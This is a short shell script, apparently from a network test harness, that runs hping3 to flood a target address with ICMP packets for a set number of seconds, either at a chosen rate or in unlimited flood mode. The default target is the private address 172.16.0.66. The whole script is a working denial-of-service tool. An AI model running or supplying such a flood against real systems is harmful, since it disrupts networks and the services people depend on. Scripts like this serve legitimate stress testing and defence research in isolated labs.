#!/bin/sh
# ICMP flood (MUST). Usage: icmpflood.sh [seconds] [rate|flood] [target]
SECS=${1:-10}; RATE=${2:-1000}; TARGET=${3:-172.16.0.66}
usage() { echo "icmpflood.sh: $1" >&2; echo "usage: icmpflood.sh [seconds] [pings per second 1-1000000 | flood] [target]" >&2; exit 2; }
case "$SECS" in ''|*[!0-9]*) usage "seconds must be a whole number, got '$SECS'" ;; esac
[ "$SECS" -ge 1 ] || usage "seconds must be at least 1"
if [ "$RATE" = "flood" ]; then
  exec timeout "$SECS" hping3 -1 --flood "$TARGET"
fi
# hping3 -i u<N> waits N microseconds between packets; u0 would be an unlimited flood
case "$RATE" in ''|*[!0-9]*) usage "rate must be a whole number or 'flood', got '$RATE'" ;; esac
[ "$RATE" -ge 1 ] && [ "$RATE" -le 1000000 ] || usage "rate must be 1-1000000 packets per second"
exec timeout "$SECS" hping3 -1 -i u$((1000000 / RATE)) "$TARGET"
